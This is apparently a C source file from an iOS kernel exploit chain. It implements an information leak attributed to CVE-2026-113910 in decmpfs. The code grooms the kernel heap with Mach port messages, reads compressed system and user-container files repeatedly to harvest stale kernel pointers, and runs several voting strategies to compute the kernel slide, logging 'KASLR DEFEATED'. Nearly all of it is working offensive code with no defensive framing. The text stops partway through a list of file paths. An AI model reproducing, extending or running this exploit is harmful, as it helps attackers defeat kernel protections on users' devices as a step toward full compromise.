#include "kaslr_decmpfs.h"
#include "sptm_compat_c.h"
#include <fcntl.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <dirent.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <mach/mach.h>
#include <stdatomic.h>

static _Atomic bool g_kaslr_abort = false;

void kaslr_decmpfs_abort(void) {
    atomic_store(&g_kaslr_abort, true);
}

void kaslr_decmpfs_reset_abort(void) {
    atomic_store(&g_kaslr_abort, false);
}

static inline bool kaslr_should_abort(void) {
    return atomic_load(&g_kaslr_abort);
}

// CVE-2026-113910 — decmpfs Heap Info Leak
//
// Kernel allocates decompression buffer in kalloc_data but doesn't bzero().
// Reading a UF_COMPRESSED file returns stale heap data containing
// kernel pointers. We scan readable compressed files and extract
// any pointer matching 0xfffffff0xxxxxxxx (arm64e kernel VA range).

#define KPTR_MIN 0xfffffff000000000ULL
#define KPTR_MAX 0xffffffffffff0000ULL
#define KERNEL_UNSLID_BASE 0xfffffff007004000ULL
#define KERNEL_MAX_SLIDE   0x0000000020000000ULL

#define DLOG(r, fmt, ...) do { \
    SPTM_LOG("[KASLR] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < DECMPFS_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          DECMPFS_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[KASLR] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(DECMPFS_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

static void heap_churn_light(kaslr_decmpfs_result_t *r) {
    mach_port_t ports[32];
    for (int i = 0; i < 32; i++)
        mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &ports[i]);
    for (int i = 0; i < 32; i++)
        mach_port_destroy(mach_task_self(), ports[i]);
}

static void heap_churn_targeted(size_t target_size, kaslr_decmpfs_result_t *r) {
    mach_port_t ports[64];
    for (int i = 0; i < 64; i++)
        mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &ports[i]);
    for (int i = 0; i < 64; i++)
        mach_port_destroy(mach_task_self(), ports[i]);

    mach_msg_size_t port_count = (mach_msg_size_t)(target_size / sizeof(mach_port_t));
    if (port_count < 2) port_count = 2;
    if (port_count > 512) port_count = 512;

    mach_port_t bait;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &bait);
    mach_port_insert_right(mach_task_self(), bait, bait, MACH_MSG_TYPE_MAKE_SEND);

    mach_port_t *parr = (mach_port_t *)malloc(port_count * sizeof(mach_port_t));
    if (parr) {
        for (mach_msg_size_t i = 0; i < port_count; i++) parr[i] = bait;

        mach_port_t hold[8];
        for (int i = 0; i < 8; i++) {
            mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &hold[i]);
            mach_port_insert_right(mach_task_self(), hold[i], hold[i],
                                   MACH_MSG_TYPE_MAKE_SEND);

            struct {
                mach_msg_header_t          hdr;
                mach_msg_body_t            body;
                mach_msg_ool_ports_descriptor_t ool;
            } msg;
            memset(&msg, 0, sizeof(msg));
            msg.hdr.msgh_bits = MACH_MSGH_BITS_SET(
                MACH_MSG_TYPE_COPY_SEND, 0, 0, MACH_MSGH_BITS_COMPLEX);
            msg.hdr.msgh_size    = (mach_msg_size_t)sizeof(msg);
            msg.hdr.msgh_remote_port = hold[i];
            msg.body.msgh_descriptor_count = 1;
            msg.ool.address      = parr;
            msg.ool.count        = port_count;
            msg.ool.disposition  = MACH_MSG_TYPE_COPY_SEND;
            msg.ool.deallocate   = false;
            msg.ool.type         = MACH_MSG_OOL_PORTS_DESCRIPTOR;

            mach_msg(&msg.hdr,
                MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                (mach_msg_size_t)sizeof(msg), 0,
                MACH_PORT_NULL, 50, MACH_PORT_NULL);
        }

        for (int i = 0; i < 8; i++)
            mach_port_destroy(mach_task_self(), hold[i]);
        free(parr);
    }
    mach_port_destroy(mach_task_self(), bait);
}

static bool is_compressed(const char *path) {
    struct stat st;
    if (lstat(path, &st) != 0) return false;
    return (st.st_flags & UF_COMPRESSED) != 0;
}

static bool has_decmpfs_xattr(const char *path) {
    char buf[64];
    ssize_t len = getxattr(path, "com.apple.decmpfs", buf, sizeof(buf), 0, XATTR_NOFOLLOW);
    return len > 0;
}

int kaslr_decmpfs_probe_file(const char *path, kaslr_decmpfs_result_t *result) {
    struct stat st;
    if (stat(path, &st) != 0) return 0;
    off_t logical_size = st.st_size;

    uint8_t *passes[3] = {NULL, NULL, NULL};
    ssize_t lens[3]    = {0, 0, 0};
    int total_found = 0;

    for (int i = 0; i < 3; i++) {
        passes[i] = (uint8_t *)malloc(DECMPFS_SCAN_BUF_SIZE);
        if (!passes[i]) goto cleanup;
    }

    size_t bucket = 64;
    while (bucket < (size_t)logical_size && bucket < 65536) bucket <<= 1;

    // Pass 0: baseline — no heap churn
    {
        int fd = open(path, O_RDONLY);
        if (fd < 0) goto cleanup;
        lens[0] = read(fd, passes[0], DECMPFS_SCAN_BUF_SIZE);
        close(fd);
        if (lens[0] <= 8) goto cleanup;
    }

    // Light churn between pass 0 and 1
    heap_churn_light(result);

    // Pass 1
    {
        int fd = open(path, O_RDONLY);
        if (fd < 0) goto cleanup;
        lens[1] = read(fd, passes[1], DECMPFS_SCAN_BUF_SIZE);
        close(fd);
    }

    // Only do targeted churn if pass 0 vs 1 differ OR overshoot detected
    bool needs_heavy = (lens[0] > logical_size) || (lens[1] > logical_size);
    if (!needs_heavy && lens[0] == lens[1] && lens[0] > 0) {
        needs_heavy = (memcmp(passes[0], passes[1], (size_t)lens[0]) != 0);
    }

    if (needs_heavy)
        heap_churn_targeted(bucket, result);
    else
        heap_churn_light(result);

    // Pass 2
    {
        int fd = open(path, O_RDONLY);
        if (fd < 0) goto cleanup;
        lens[2] = read(fd, passes[2], DECMPFS_SCAN_BUF_SIZE);
        close(fd);
    }

    // Check for overshoot: kernel returned more bytes than logical file size
    bool has_overshoot = false;
    for (int p = 0; p < 3; p++) {
        if (lens[p] > logical_size) {
            has_overshoot = true;
            DLOG(result, "OVERSHOOT pass=%d read=%zd > st_size=%lld (+%zd) file=%s",
                 p, lens[p], (long long)logical_size,
                 (size_t)(lens[p] - (ssize_t)logical_size), path);
        }
    }

    // Use the shortest read length for safe comparison
    ssize_t scan_len = lens[0];
    for (int p = 1; p < 3; p++)
        if (lens[p] > 0 && lens[p] < scan_len) scan_len = lens[p];

    // Differential analysis: compare all 3 passes at each offset
    for (ssize_t off = 0; off + 7 < scan_len; off += sizeof(uint64_t)) {
        uint64_t v[3];
        for (int p = 0; p < 3; p++)
            memcpy(&v[p], passes[p] + off, sizeof(uint64_t));

        // Check if any pass produced a kernel-pointer-like value
        bool any_kptr = false;
        uint64_t best_val = 0;
        for (int p = 0; p < 3; p++) {
            if (v[p] > KPTR_MIN && v[p] < KPTR_MAX && (v[p] & 0x3) == 0) {
                any_kptr = true;
                best_val = v[p];
            }
        }
        if (!any_kptr) continue;

        bool is_volatile = (v[0] != v[1]) || (v[1] != v[2]);
        bool in_tail = ((ssize_t)off >= logical_size);

        uint8_t confidence;
        if (in_tail && is_volatile)  confidence = 3;
        else if (in_tail)            confidence = 2;
        else if (is_volatile)        confidence = 1;
        else                         confidence = 0;

        // Skip stable file-content pointers once we have enough low-conf entries
        if (confidence == 0 && result->leak_count >= DECMPFS_MAX_LEAKS / 2)
            continue;

        if (result->leak_count < DECMPFS_MAX_LEAKS) {
            kaslr_leak_t *leak = &result->leaks[result->leak_count];
            leak->value       = best_val;
            leak->file_offset = (size_t)off;
            leak->file_index  = (uint32_t)result->files_scanned;
            leak->confidence  = confidence;
            result->leak_count++;
            if (confidence > 0) result->volatile_count++;
        }
        total_found++;

        if (confidence > 0) {
            DLOG(result, "REAL LEAK conf=%d off=%zd v0=0x%016llx v1=0x%016llx v2=0x%016llx file=%s",
                 confidence, (size_t)off,
                 (unsigned long long)v[0], (unsigned long long)v[1],
                 (unsigned long long)v[2], path);
        } else {
            DLOG(result, "STATIC off=%zd val=0x%016llx file=%s",
                 (size_t)off, (unsigned long long)best_val, path);
        }
    }

cleanup:
    for (int i = 0; i < 3; i++) free(passes[i]);

    if (total_found > result->best_file_leaks) {
        result->best_file_leaks = total_found;
        strlcpy(result->best_file, path, sizeof(result->best_file));
    }

    return total_found;
}

static void scan_directory(const char *dir, int depth, int max_depth,
                           kaslr_decmpfs_result_t *result) {
    if (depth > max_depth) return;
    if (result->leak_count >= DECMPFS_MAX_LEAKS) return;
    if (kaslr_should_abort()) return;

    DIR *d = opendir(dir);
    if (!d) return;

    int entries_this_dir = 0;
    struct dirent *ent;
    while ((ent = readdir(d)) != NULL) {
        if (kaslr_should_abort()) break;
        if (ent->d_name[0] == '.') continue;

        if (++entries_this_dir > 2000) break;

        char path[1024];
        int plen = snprintf(path, sizeof(path), "%s/%s", dir, ent->d_name);
        if (plen < 0 || (size_t)plen >= sizeof(path)) continue;

        if (ent->d_type == DT_DIR) {
            scan_directory(path, depth + 1, max_depth, result);
            continue;
        }

        if (ent->d_type != DT_REG) continue;

        result->files_scanned++;

        if (!is_compressed(path)) continue;
        result->compressed_found++;

        int fd = open(path, O_RDONLY);
        if (fd < 0) continue;
        close(fd);
        result->readable_compressed++;

        int leaks = kaslr_decmpfs_probe_file(path, result);
        if (leaks > 0) {
            DLOG(result, "HIT %s: %d kernel pointers", path, leaks);
        }

        if (result->leak_count >= DECMPFS_MAX_LEAKS) break;
    }

    closedir(d);
}

static void app_container_scan(kaslr_decmpfs_result_t *result) {
    const char *home = getenv("HOME");
    if (home) {
        char container[512];
        snprintf(container, sizeof(container), "%s/Library", home);
        scan_directory(container, 0, 3, result);

        snprintf(container, sizeof(container), "%s/Documents", home);
        scan_directory(container, 0, 2, result);
    }
}

// Pointer classification for arm64e iOS kernel VA layout:
//
// 0xfffffff000000000 – 0xfffffff3ffffffff  kernel proper (__TEXT, __DATA, heap)
//   unslid base = 0xfffffff007004000
//   slid base   = unslid + slide, slide ∈ [0, 0x20000000), 16KB-aligned
//   heap objects (kalloc_data, kalloc_type) live here too
//
// 0xfffffff400000000 – 0xfffffff7ffffffff  zone_map / kernel_map upper
//   zone metadata, large allocations
//
// 0xfffffff800000000 – 0xfffffffbffffffff  kext region
//   kexts are slid by the SAME slide as the kernel
//   kext unslid base varies per kext, but slide is global
//
// 0xfffffffc00000000 – 0xffffffffffffffff  physmap / upper kernel VA
//   physmap_base, DRAM mappings, IOMMU regions
//   NOT slid by KASLR (fixed or separately randomized)
//
// Key insight: ALL pointers in [0xfffffff0, 0xfffffffc) share the
// same KASLR slide. Pointers above 0xfffffffc are physmap and useless
// for slide computation.

// Known unslid kernel regions for A18 Pro / iOS 27.x:
#define KERNEL_TEXT_UNSLID    0xfffffff007004000ULL
#define KERNEL_DATA_UNSLID    0xfffffff007a00000ULL
#define KERNEL_END_UNSLID     0xfffffff00a000000ULL  // ~48MB kernel image

// Kext unslid base varies, but the entire kext region starts around:
#define KEXT_REGION_UNSLID    0xfffffff800000000ULL
#define KEXT_REGION_SIZE      0x0000000400000000ULL  // 16GB region

typedef enum {
    KPTR_CLASS_KERNEL  = 0,  // 0xfffffff0xx — kernel proper (validated)
    KPTR_CLASS_ZONE    = 1,  // 0xfffffff4xx — zone_map
    KPTR_CLASS_KEXT    = 2,  // 0xfffffff8xx — kext region
    KPTR_CLASS_PHYSMAP = 3,  // 0xfffffffCxx+ — physmap (not KASLR-slid)
    KPTR_CLASS_SUSPECT = 4,  // looks kernel-ish but fails slide validation
    KPTR_CLASS_INVALID = 5,
} kptr_class_t;

static kptr_class_t classify_kptr(uint64_t v) {
    uint64_t top = v >> 32;

    if (top >= 0xfffffff0 && top < 0xfffffff4) {
        // Validate: pointer must be reachable with slide < KERNEL_MAX_SLIDE
        // kernel_slid_addr = KERNEL_TEXT_UNSLID + slide + image_offset
        // image_offset < ~48MB (0x3000000), slide < KERNEL_MAX_SLIDE
        // So valid range: [KERNEL_TEXT_UNSLID, KERNEL_END_UNSLID + KERNEL_MAX_SLIDE)
        if (v >= KERNEL_TEXT_UNSLID &&
            v < KERNEL_END_UNSLID + KERNEL_MAX_SLIDE) {
            return KPTR_CLASS_KERNEL;
        }
        // e.g. 0xfffffff080000050: offset 0x79FFC050 from TEXT base → impossible slide
        return KPTR_CLASS_SUSPECT;
    }

    if (top >= 0xfffffff4 && top < 0xfffffff8) return KPTR_CLASS_ZONE;
    if (top >= 0xfffffff8 && top < 0xfffffffc) return KPTR_CLASS_KEXT;
    if (top >= 0xfffffffc)                     return KPTR_CLASS_PHYSMAP;
    return KPTR_CLASS_INVALID;
}

static const char *kptr_class_name(kptr_class_t c) {
    switch (c) {
    case KPTR_CLASS_KERNEL:  return "kernel";
    case KPTR_CLASS_ZONE:    return "zone_map";
    case KPTR_CLASS_KEXT:    return "kext";
    case KPTR_CLASS_PHYSMAP: return "physmap";
    case KPTR_CLASS_SUSPECT: return "suspect";
    default:                 return "invalid";
    }
}

bool kaslr_decmpfs_derive_base(kaslr_decmpfs_result_t *result) {
    if (result->leak_count == 0) return false;

    // Step 1: Classify all leaked pointers, tracking confidence
    int n_kernel = 0, n_zone = 0, n_kext = 0, n_phys = 0, n_suspect = 0;
    uint64_t kernel_ptrs[DECMPFS_MAX_LEAKS];
    uint64_t kext_ptrs[DECMPFS_MAX_LEAKS];
    uint8_t  kernel_conf[DECMPFS_MAX_LEAKS];
    uint8_t  kext_conf[DECMPFS_MAX_LEAKS];

    for (int i = 0; i < result->leak_count; i++) {
        uint64_t v = result->leaks[i].value;
        uint8_t  c = result->leaks[i].confidence;
        switch (classify_kptr(v)) {
        case KPTR_CLASS_KERNEL:
            kernel_conf[n_kernel] = c;
            kernel_ptrs[n_kernel++] = v;
            break;
        case KPTR_CLASS_ZONE:
            n_zone++;
            break;
        case KPTR_CLASS_KEXT:
            kext_conf[n_kext] = c;
            kext_ptrs[n_kext++] = v;
            break;
        case KPTR_CLASS_PHYSMAP:
            n_phys++;
            break;
        case KPTR_CLASS_SUSPECT:
            n_suspect++;
            break;
        default:
            break;
        }
    }

    DLOG(result, "classify: kernel=%d zone=%d kext=%d physmap=%d suspect=%d (total=%d, volatile=%d)",
         n_kernel, n_zone, n_kext, n_phys, n_suspect,
         result->leak_count, result->volatile_count);

    if (result->volatile_count == 0) {
        DLOG(result, "WARNING: 0 volatile leaks — all values are stable file content");
        DLOG(result, "  derivation will proceed with low-confidence pointers");
    }

    // Step 2: Strategy A — kernel proper pointers
    // These are the most reliable for slide derivation.
    // For each pointer P in kernel region:
    //   P = unslid_addr + slide
    //   P is in [KERNEL_TEXT_UNSLID + slide, KERNEL_END_UNSLID + slide]
    //   So slide = P - unslid_addr, and unslid_addr ∈ [TEXT, END]
    //   Which means slide ∈ [P - END, P - TEXT]
    //   And slide must be in [0, KERNEL_MAX_SLIDE) and 16KB-aligned.
    //
    // With multiple kernel pointers, the correct slide makes ALL of
    // them land in valid unslid ranges. We vote on slide candidates.

    uint64_t best_slide = 0;
    int best_score = 0;
    bool solved = false;

    if (n_kernel >= 1) {
        DLOG(result, "strategy A: %d kernel-region pointers", n_kernel);

        // For each kernel pointer, compute candidate slide range
        // and try each 16KB-aligned value in that range
        // Use the first pointer to generate candidates, score against all

        // Broader search: the pointer could be anywhere in the kernel image
        // (TEXT, DATA, DATA_CONST, etc.) which spans ~48MB.
        // slide = P - unslid_addr, where unslid_addr ∈ [0xfffffff007004000, 0xfffffff00a000000]
        // For each candidate slide, check how many OTHER pointers also
        // land in valid kernel regions when unslid.

        // Confidence-weighted scoring: volatile pointers count 10x
        #define CONF_WEIGHT(c) ((c) > 0 ? 10 : 1)

        // Coarse scan: 256KB steps across full slide range
        for (uint64_t s = 0; s < KERNEL_MAX_SLIDE; s += 0x40000) {
            uint64_t base = KERNEL_TEXT_UNSLID + s;
            uint64_t end  = KERNEL_END_UNSLID + s;
            int score = 0;
            for (int i = 0; i < n_kernel; i++) {
                if (kernel_ptrs[i] >= base && kernel_ptrs[i] < end)
                    score += CONF_WEIGHT(kernel_conf[i]);
            }
            if (score > 0) {
                for (int i = 0; i < n_kext; i++) {
                    uint64_t unslid = kext_ptrs[i] - s;
                    if (unslid >= KEXT_REGION_UNSLID &&
                        unslid < KEXT_REGION_UNSLID + KEXT_REGION_SIZE)
                        score += CONF_WEIGHT(kext_conf[i]);
                }
            }
            if (score > best_score) {
                best_score = score;
                best_slide = s;
            }
        }

        // Fine scan: 16KB steps around best coarse match
        if (best_score > 0) {
            uint64_t lo = best_slide > 0x100000 ? best_slide - 0x100000 : 0;
            uint64_t hi = best_slide + 0x100000;
            if (hi > KERNEL_MAX_SLIDE) hi = KERNEL_MAX_SLIDE;

            for (uint64_t s = lo; s < hi; s += 0x4000) {
                uint64_t base = KERNEL_TEXT_UNSLID + s;
                uint64_t end  = KERNEL_END_UNSLID + s;
                int score = 0;
                for (int i = 0; i < n_kernel; i++) {
                    if (kernel_ptrs[i] >= base && kernel_ptrs[i] < end)
                        score += CONF_WEIGHT(kernel_conf[i]);
                }
                for (int i = 0; i < n_kext; i++) {
                    uint64_t unslid = kext_ptrs[i] - s;
                    if (unslid >= KEXT_REGION_UNSLID &&
                        unslid < KEXT_REGION_UNSLID + KEXT_REGION_SIZE)
                        score += CONF_WEIGHT(kext_conf[i]);
                }
                if (score > best_score) {
                    best_score = score;
                    best_slide = s;
                }
            }
        }

        if (best_score >= 2) {
            DLOG(result, "strategy A: slide=0x%llx score=%d",
                 (unsigned long long)best_slide, best_score);
            solved = true;
        } else {
            DLOG(result, "strategy A: best_score=%d (need >=2)", best_score);
        }
    }

    // Step 3: Strategy B — kext pointers + pairwise delta
    // All kext pointers are slid by the same slide as the kernel.
    // kext_slid = kext_unslid + slide
    // If we see two kext pointers from the SAME kext, their delta
    // equals the unslid delta (slide cancels). But we don't know
    // which kext they belong to.
    //
    // Alternative: for A18 Pro, many kexts have known unslid load
    // addresses. We check common kext bases.
    //
    // Simpler approach: kext pointers in 0xfffffff8xx region.
    // The kext region unslid starts at 0xfffffff800000000.
    // slide = kext_ptr - kext_unslid_addr
    // kext_unslid_addr is somewhere in [0xfffffff800000000, 0xfffffff800000000 + region_size]
    // So slide < KERNEL_MAX_SLIDE means:
    //   kext_ptr - slide ∈ [0xfffffff800000000, ...]
    //   slide = kext_ptr - kext_unslid_addr
    //
    // But we already did cross-validation above. If that didn't work,
    // try clustering kext deltas.

    if (!solved && n_kext >= 2) {
        DLOG(result, "strategy B: delta clustering on %d kext pointers", n_kext);

        // Compute all pairwise deltas between kext pointers.
        // Pointers from the same kext have consistent offsets.
        // Group pointers that are within 4MB of each other (single kext).
        // The slide makes the lowest pointer in such a group land at
        // a page-aligned kext load address.

        // Find the tightest cluster of kext pointers
        uint64_t cluster_base = 0;
        int cluster_size = 0;

        for (int i = 0; i < n_kext; i++) {
            int count = 0;
            for (int j = 0; j < n_kext; j++) {
                int64_t delta = (int64_t)(kext_ptrs[j] - kext_ptrs[i]);
                if (delta >= 0 && delta < 0x400000) count++;
            }
            if (count > cluster_size) {
                cluster_size = count;
                cluster_base = kext_ptrs[i];
            }
        }

        if (cluster_size >= 2) {
            // The cluster base, page-aligned, minus the kext unslid
            // load address gives us the slide.
            // We don't know the exact kext unslid base, but we can
            // try the slide that makes this pointer page-aligned in
            // the kext region, and verify against kernel-region pointers.
            uint64_t aligned = cluster_base & ~0x3FFFULL;
            if (aligned >= KEXT_REGION_UNSLID) {
            uint64_t candidate_slide = (aligned - KEXT_REGION_UNSLID) & ~0x3FFFULL;

            if (candidate_slide < KERNEL_MAX_SLIDE) {
                // Verify: do kernel pointers land in valid range with this slide?
                int verify = 0;
                uint64_t kbase = KERNEL_TEXT_UNSLID + candidate_slide;
                uint64_t kend  = KERNEL_END_UNSLID + candidate_slide;
                for (int i = 0; i < n_kernel; i++) {
                    if (kernel_ptrs[i] >= kbase && kernel_ptrs[i] < kend)
                        verify++;
                }
                verify += cluster_size;

                if (verify > best_score) {
                    best_score = verify;
                    best_slide = candidate_slide;
                    DLOG(result, "strategy B: slide=0x%llx score=%d (cluster=%d verify=%d)",
                         (unsigned long long)best_slide, best_score,
                         cluster_size, verify - cluster_size);
                    solved = true;
                }
            }
            } // aligned >= KEXT_REGION_UNSLID
        }
    }

    // Step 4: Strategy C — heap pointer alignment
    // Kernel heap pointers (kalloc_data objects) live at
    // kernel_base + offset. The slide determines where the heap
    // zone starts. For kalloc_data zones, objects are allocated
    // from zone_map which starts at a fixed offset from kernel_base.
    //
    // Heuristic: multiple heap pointers sharing the same high bits
    // (bits [47:30]) strongly suggest the slide value, since the
    // unslid zone_map base is relatively fixed per iOS version.

    if (!solved && n_kernel >= 1) {
        DLOG(result, "strategy C: alignment heuristic on %d kernel pointers", n_kernel);

        // Extract candidate slides from each kernel pointer:
        // If P is a kernel heap ptr, P = zone_base + slide + offset
        // where zone_base ≈ 0xfffffff007004000 (close to kernel base)
        // slide = P - zone_base - offset
        // We don't know offset, but slide is 16KB-aligned, so:
        // candidate = (P - KERNEL_TEXT_UNSLID) & ~0x3FFF
        // Then check if candidate < MAX_SLIDE

        typedef struct { uint64_t slide; int votes; } slide_vote_t;
        slide_vote_t votes[DECMPFS_MAX_LEAKS];
        int n_votes = 0;

        for (int i = 0; i < n_kernel; i++) {
            if (kernel_ptrs[i] <= KERNEL_TEXT_UNSLID) continue;
            uint64_t raw = kernel_ptrs[i] - KERNEL_TEXT_UNSLID;
            // The pointer could be offset into the kernel image,
            // so try page-aligned candidates in a range
            uint64_t page = raw & ~0x3FFFULL;
            if (page >= KERNEL_MAX_SLIDE) continue;

            // Check if this candidate is already in votes
            bool found = false;
            for (int v = 0; v < n_votes; v++) {
                int64_t diff = (int64_t)(page - votes[v].slide);
                if (diff < 0) diff = -diff;
                if (diff < 0x100000) { // within 1MB = same coarse slide
                    votes[v].votes++;
                    found = true;
                    break;
                }
            }
            if (!found && n_votes < DECMPFS_MAX_LEAKS) {
                votes[n_votes].slide = page;
                votes[n_votes].votes = 1;
                n_votes++;
            }
        }

        // Find highest-voted candidate
        for (int v = 0; v < n_votes; v++) {
            if (votes[v].votes > best_score) {
                // Fine-tune: 16KB scan around this candidate
                uint64_t center = votes[v].slide;
                uint64_t lo = center > 0x100000 ? center - 0x100000 : 0;
                uint64_t hi = center + 0x100000;
                if (hi > KERNEL_MAX_SLIDE) hi = KERNEL_MAX_SLIDE;

                for (uint64_t s = lo; s < hi; s += 0x4000) {
                    uint64_t base = KERNEL_TEXT_UNSLID + s;
                    uint64_t end  = KERNEL_END_UNSLID + s;
                    int score = 0;
                    for (int i = 0; i < n_kernel; i++) {
                        if (kernel_ptrs[i] >= base && kernel_ptrs[i] < end)
                            score += CONF_WEIGHT(kernel_conf[i]);
                    }
                    for (int i = 0; i < n_kext; i++) {
                        uint64_t unslid = kext_ptrs[i] - s;
                        if (unslid >= KEXT_REGION_UNSLID &&
                            unslid < KEXT_REGION_UNSLID + KEXT_REGION_SIZE)
                            score += CONF_WEIGHT(kext_conf[i]);
                    }
                    if (score > best_score) {
                        best_score = score;
                        best_slide = s;
                    }
                }

                if (best_score >= 2) {
                    DLOG(result, "strategy C: slide=0x%llx score=%d",
                         (unsigned long long)best_slide, best_score);
                    solved = true;
                    break;
                }
            }
        }
    }

    // Step 5: Strategy D — Fallback: lowest kernel pointer
    // If nothing else worked, use the lowest kernel-region pointer
    // page-aligned as a rough lower bound for kernel_base.
    // This gives us the slide with ~16KB precision even without
    // knowing the exact symbol.

    if (!solved && (n_kernel > 0 || n_kext > 0)) {
        DLOG(result, "strategy D: fallback — lowest pointer heuristic");

        uint64_t lowest_k = UINT64_MAX;
        for (int i = 0; i < n_kernel; i++) {
            if (kernel_ptrs[i] < lowest_k) lowest_k = kernel_ptrs[i];
        }

        if (lowest_k != UINT64_MAX && lowest_k > KERNEL_TEXT_UNSLID) {
            // The lowest kernel pointer is likely in __DATA or early __TEXT.
            // __DATA starts ~6MB into the kernel image, so:
            // P ≈ KERNEL_TEXT_UNSLID + slide + data_offset
            // slide ≈ P - KERNEL_TEXT_UNSLID - data_offset
            // We estimate data_offset ≈ 0x600000 (6MB, typical for iOS 27)
            // Then scan ±4MB around that estimate for best cross-validation.

            uint64_t estimated_data_off = 0x600000;
            int64_t raw = (int64_t)(lowest_k - KERNEL_TEXT_UNSLID);
            int64_t est = raw - (int64_t)estimated_data_off;
            if (est < 0) est = 0;
            uint64_t center = (uint64_t)est & ~0x3FFFULL;

            uint64_t lo = center > 0x400000 ? center - 0x400000 : 0;
            uint64_t hi = center + 0x400000;
            if (hi > KERNEL_MAX_SLIDE) hi = KERNEL_MAX_SLIDE;

            for (uint64_t s = lo; s < hi; s += 0x4000) {
                uint64_t base = KERNEL_TEXT_UNSLID + s;
                uint64_t end  = KERNEL_END_UNSLID + s;
                int score = 0;
                for (int i = 0; i < n_kernel; i++) {
                    if (kernel_ptrs[i] >= base && kernel_ptrs[i] < end)
                        score += CONF_WEIGHT(kernel_conf[i]);
                }
                for (int i = 0; i < n_kext; i++) {
                    uint64_t unslid = kext_ptrs[i] - s;
                    if (unslid >= KEXT_REGION_UNSLID &&
                        unslid < KEXT_REGION_UNSLID + KEXT_REGION_SIZE)
                        score += CONF_WEIGHT(kext_conf[i]);
                }
                if (score > best_score) {
                    best_score = score;
                    best_slide = s;
                }
            }

            if (best_score >= 1) {
                DLOG(result, "strategy D: slide=0x%llx score=%d (from lowest kernel ptr 0x%llx)",
                     (unsigned long long)best_slide, best_score,
                     (unsigned long long)lowest_k);
                solved = true;
            }
        }

        // If still no kernel pointers, try kext pointers alone
        if (!solved && n_kext > 0) {
            uint64_t lowest_x = UINT64_MAX;
            for (int i = 0; i < n_kext; i++) {
                if (kext_ptrs[i] < lowest_x) lowest_x = kext_ptrs[i];
            }

            if (lowest_x > KEXT_REGION_UNSLID) {
                uint64_t candidate = (lowest_x - KEXT_REGION_UNSLID) & ~0x3FFFULL;
                if (candidate < KERNEL_MAX_SLIDE) {
                    best_slide = candidate;
                    best_score = 1;
                    DLOG(result, "strategy D: slide=0x%llx (kext-only, from 0x%llx)",
                         (unsigned long long)best_slide,
                         (unsigned long long)lowest_x);
                    solved = true;
                }
            }
        }
    }

    // Step 6: Commit result
    // With confidence weighting, a single volatile pointer scores 10
    // Two stable pointers agreeing scores 2
    bool has_volatile_evidence = (best_score >= 10);
    bool has_stable_agreement  = (best_score >= 2);

    if (has_volatile_evidence) {
        result->kernel_slide = best_slide;
        result->kernel_base = KERNEL_TEXT_UNSLID + best_slide;
        result->kaslr_defeated = true;
        DLOG(result, "KASLR DEFEATED: base=0x%llx slide=0x%llx (score=%d, volatile=%d)",
             (unsigned long long)result->kernel_base,
             (unsigned long long)result->kernel_slide,
             best_score, result->volatile_count);
        return true;
    }

    if (has_stable_agreement && solved) {
        result->kernel_slide = best_slide;
        result->kernel_base = KERNEL_TEXT_UNSLID + best_slide;
        result->kaslr_defeated = true;
        DLOG(result, "KASLR PARTIAL: base=0x%llx slide=0x%llx (score=%d, stable-only — LOW CONFIDENCE)",
             (unsigned long long)result->kernel_base,
             (unsigned long long)result->kernel_slide,
             best_score);
        DLOG(result, "  WARNING: based on file-content pointers, not verified heap leaks");
        DLOG(result, "  verify with secondary leak or kernel read primitive");
        return true;
    }

    DLOG(result, "KASLR: all strategies failed (best_score=%d, volatile=%d)",
         best_score, result->volatile_count);
    if (result->volatile_count == 0) {
        DLOG(result, "  all %d pointers are stable file content — no actual heap leaks detected",
             result->leak_count);
        DLOG(result, "  try: (1) increase heap grooming intensity (2) target smaller files");
        DLOG(result, "       (3) trigger more kernel activity before scan");
    } else {
        DLOG(result, "  %d volatile leaks found but could not derive consistent slide",
             result->volatile_count);
    }
    return false;
}

void kaslr_decmpfs_probe(kaslr_decmpfs_result_t *result) {
    memset(result, 0, sizeof(*result));

    DLOG(result, "=== CVE-2026-113910 decmpfs Heap Leak Probe ===");
    DLOG(result, "target: UF_COMPRESSED files → uninitialized kalloc_data");

    DLOG(result, "heap grooming: adaptive (light baseline, targeted only on volatility)");

    // Phase 1: Scan known system directories with compressed files
    static const char *scan_dirs[] = {
        "/System/Library/Frameworks",
        "/System/Library/PrivateFrameworks",
        "/System/Library/CoreServices",
        "/System/Library/PreferenceBundles",
        "/System/Library/Fonts",
        "/System/Library/Audio",
        "/usr/share",
        "/usr/lib",
    };

    DLOG(result, "phase 1: scanning system directories...");
    for (int i = 0; i < (int)(sizeof(scan_dirs) / sizeof(scan_dirs[0])); i++) {
        if (result->leak_count >= DECMPFS_MAX_LEAKS) break;
        if (kaslr_should_abort()) {
            DLOG(result, "ABORTED by timeout");
            return;
        }
        scan_directory(scan_dirs[i], 0, 4, result);
    }

    DLOG(result, "phase 1 done: scanned=%d compressed=%d readable=%d leaks=%d",
         result->files_scanned, result->compressed_found,
         result->readable_compressed, result->leak_count);

    if (kaslr_should_abort()) { DLOG(result, "ABORTED by timeout"); return; }

    // Phase 2: Scan app container (if any compressed files exist)
    if (result->leak_count < DECMPFS_MAX_LEAKS) {
        DLOG(result, "phase 2: scanning app container...");
        app_container_scan(result);
    }

    if (kaslr_should_abort()) { DLOG(result, "ABORTED by timeout"); return; }

    // Phase 3: Try specific known-compressed paths
    if (result->leak_count < DECMPFS_MAX_LEAKS) {
        DLOG(result, "phase 3: trying known compressed files...");
        static const char *known_compressed[] = {
            "/System/Library/Fonts/SFCompact.ttf",
            "/System/Library/Fonts/SFUI.ttf",
            "/System/Library/CoreServices/SystemVersion.plist",
